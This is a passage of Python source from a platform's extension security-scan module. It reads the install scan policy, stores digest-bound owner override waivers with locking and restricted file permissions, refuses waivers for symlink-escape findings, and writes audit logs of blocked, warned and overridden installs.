# ---------------------------------------------------------------------------
# Policy evaluation, explicit owner override waivers, and audit logging
# ---------------------------------------------------------------------------

def get_install_scan_policy() -> ScanPolicy:
    """Read live ``skills.install_scan_policy`` setting (defaults to ``"block"``)."""
    env_override = os.environ.get("OPENPROGRAM_INSTALL_SCAN_POLICY", "").strip().lower()
    if env_override in VALID_SCAN_POLICIES:
        return env_override  # type: ignore[return-value]
    try:
        from openprogram.state.user import config as user_config

        cfg = user_config.read_config()
        skills_cfg = cfg.get("skills") if isinstance(cfg, dict) else None
        raw_val = skills_cfg.get("install_scan_policy") if isinstance(skills_cfg, dict) else None
        val = str(raw_val or DEFAULT_SCAN_POLICY).strip().lower()
        if val in VALID_SCAN_POLICIES:
            return val  # type: ignore[return-value]
    except Exception:
        _log.debug("failed reading skills.install_scan_policy; defaulting to %s", DEFAULT_SCAN_POLICY, exc_info=True)
    return DEFAULT_SCAN_POLICY


def _overrides_path() -> Path:
    from openprogram.state.paths import get_state_dir

    return get_state_dir() / "extension-scan-overrides.json"


_OVERRIDES_LOCK = threading.RLock()


def _load_overrides_locked(path: Path) -> dict[str, dict[str, Any]]:
    try:
        data = json.loads(path.read_text(encoding="utf-8"))
        rows = data.get("overrides") if isinstance(data, dict) else None
        if isinstance(rows, dict):
            return {str(k): dict(v) for k, v in rows.items() if isinstance(v, dict)}
    except FileNotFoundError:
        return {}
    except (OSError, ValueError):
        _log.warning("scan overrides store unreadable at %s; treating as empty", path, exc_info=True)
    return {}


def _save_overrides_locked(path: Path, overrides: dict[str, dict[str, Any]]) -> None:
    from openprogram.host._platform.filesystem import replace_file

    path.parent.mkdir(parents=True, exist_ok=True)
    tmp = path.with_name(f".{path.name}.{os.getpid()}.tmp")
    tmp.write_text(
        json.dumps({"version": 1, "overrides": overrides}, indent=2, ensure_ascii=False),
        encoding="utf-8",
    )
    if os.name == "posix":
        os.chmod(tmp, 0o600)
    replace_file(tmp, path)
    if os.name == "posix":
        os.chmod(path, 0o600)


def record_scan_override(
    kind: str,
    key: str,
    sha256: str,
    *,
    reason: str = "owner_override",
    findings: tuple[ScanFinding, ...] = (),
) -> None:
    """Record an explicit owner override for a specific ``(kind, key, sha256)`` digest.

    Refuses recording an override for unwaivable findings such as ``SYMLINK_ESCAPE``.
    """
    if any(f.rule_id in _UNWAIVABLE_RULE_IDS for f in findings):
        raise ValueError("symlink-escape findings cannot be overridden")
    from openprogram.host._platform.locking import advisory_lock

    ckey = f"{kind.strip().lower()}:{key.strip()}"
    path = _overrides_path()
    with _OVERRIDES_LOCK, advisory_lock(path.with_name(f"{path.name}.lock")):
        rows = _load_overrides_locked(path)
        rows[ckey] = {
            "kind": kind.strip().lower(),
            "key": key.strip(),
            "sha256": str(sha256).strip().lower(),
            "reason": str(reason or "owner_override")[:160],
            "rule_ids": sorted({f.rule_id for f in findings}),
            "recorded_at": time.time(),
        }
        _save_overrides_locked(path, rows)


def has_scan_override(kind: str, key: str, sha256: str) -> bool:
    """Return True if the exact ``(kind, key, sha256)`` digest has an explicit scan override."""
    clean_sha = str(sha256 or "").strip().lower()
    if not clean_sha:
        return False
    ckey = f"{kind.strip().lower()}:{key.strip()}"
    path = _overrides_path()
    with _OVERRIDES_LOCK:
        row = _load_overrides_locked(path).get(ckey)
    return isinstance(row, dict) and str(row.get("sha256") or "").strip().lower() == clean_sha


def remove_scan_override(kind: str, key: str) -> bool:
    """Remove any explicit scan override for ``(kind, key)``."""
    from openprogram.host._platform.locking import advisory_lock

    ckey = f"{kind.strip().lower()}:{key.strip()}"
    path = _overrides_path()
    if not path.exists():
        return False
    with _OVERRIDES_LOCK, advisory_lock(path.with_name(f"{path.name}.lock")):
        rows = _load_overrides_locked(path)
        if ckey not in rows:
            return False
        rows.pop(ckey, None)
        _save_overrides_locked(path, rows)
        return True


def _audit_scan_event(
    *,
    kind: str,
    subject: str,
    policy: str,
    report: ScanReport,
    allowed: bool,
    overridden: bool,
) -> None:
    payload = {
        "kind": kind,
        "subject": subject,
        "policy": policy,
        "verdict": report.verdict,
        "trust_tier": report.trust_tier,
        "allowed": allowed,
        "overridden": overridden,
        "rule_ids": sorted({f.rule_id for f in report.findings}),
        "blocking_count": len(report.blocking_findings),
        "warning_count": len(report.warning_findings),
        "summary": report.summary(),
        "ts": time.time(),
    }
    if not allowed:
        _log.warning("security scan BLOCKED %s %r (%s): %s", kind, subject, policy, report.summary())
    elif overridden:
        _log.warning("security scan OVERRIDDEN for %s %r (%s): %s", kind, subject, policy, report.summary())
    elif report.verdict != "clean":
        _log.warning("security scan WARNING for %s %r (%s): %s", kind, subject, policy, report.summary())

    try:
        from openprogram.state import event_sink

        event_sink.emit_safe("security.extension_scan", "safeguards", payload)
    except Exception:
        _log.debug("extension scan event emit skipped", exc_info=True)

    # Best-effort persistent audit trail for non-clean or overridden events.
    if report.verdict != "clean" or overridden:
        try:
            from openprogram.state.paths import get_state_dir

            audit_file = get_state_dir() / "audit" / "extension_scan.jsonl"
            audit_file.parent.mkdir(parents=True, exist_ok=True)
            with audit_file.open("a", encoding="utf-8") as fh:
                fh.write(json.dumps(payload, ensure_ascii=False) + "\n")
        except Exception:
            _log.debug("failed appending extension scan audit record", exc_info=True)


def evaluate_scan_policy(
    report: ScanReport,
    *,
    kind: str = "skill",
    subject: str = "",
    policy: str | None = None,
    force: bool = False,
    owner_override: bool = False,
) -> tuple[bool, str]:
    """Decide whether an extension with ``report`` may proceed under ``policy``.

    Returns ``(allowed, detail)`` and emits structured audit logs on warnings,
    blocks, and explicit overrides. Unwaivable findings (such as
    ``SYMLINK_ESCAPE``) are NEVER waived by ``force`` or ``owner_override``.
    """
    eff_policy = (policy or get_install_scan_policy()).strip().lower()
    if eff_policy not in VALID_SCAN_POLICIES:
        eff_policy = DEFAULT_SCAN_POLICY

    if eff_policy == "off":
        return True, "scan_policy_off"

    if report.verdict == "clean":
        return True, "clean"

    if report.verdict == "warn":
        _audit_scan_event(
            kind=kind,
            subject=subject or report.target,
            policy=eff_policy,
            report=report,
            allowed=True,
            overridden=False,
        )
        return True, report.summary()

    # report.verdict == "block"
    if report.has_unwaivable_findings:
        _audit_scan_event(
            kind=kind,
            subject=subject or report.target,
            policy=eff_policy,
            report=report,
            allowed=False,
            overridden=False,
        )
        return False, f"unwaivable containment violation: {report.summary()}"

    if eff_policy == "warn":
        _audit_scan_event(
            kind=kind,
            subject=subject or report.target,
            policy=eff_policy,
            report=report,
            allowed=True,
            overridden=False,
        )
        return True, report.summary()

    if force or owner_override:
        _audit_scan_event(
            kind=kind,
            subject=subject or report.target,
            policy=eff_policy,
            report=report,
            allowed=True,
            overridden=True,
        )
        return True, f"override accepted: {report.summary()}"

    _audit_scan_event(
        kind=kind,
        subject=subject or report.target,
        policy=eff_policy,
        report=report,
        allowed=False,
        overridden=False,
    )
    return False, report.summary()


__all__ = [
    "DEFAULT_MAX_FILES",
    "DEFAULT_MAX_FILE_BYTES",
    "DEFAULT_MAX_TOTAL_BYTES",
    "DEFAULT_SCAN_POLICY",
    "ScanFinding",
    "ScanPolicy",
    "ScanReport",
    "SecurityScanBlockedError",
    "VALID_SCAN_POLICIES",
    "Verdict",
    "clear_scan_cache",
    "compute_skill_directory_sha256",
    "compute_staged_sha256",
    "evaluate_scan_policy",
    "get_install_scan_policy",
    "has_scan_override",
    "record_scan_override",
    "remove_scan_override",
    "scan_directory",
    "scan_directory_cached",
    "scan_file",
    "scan_staged_files",
    "scan_text",
]
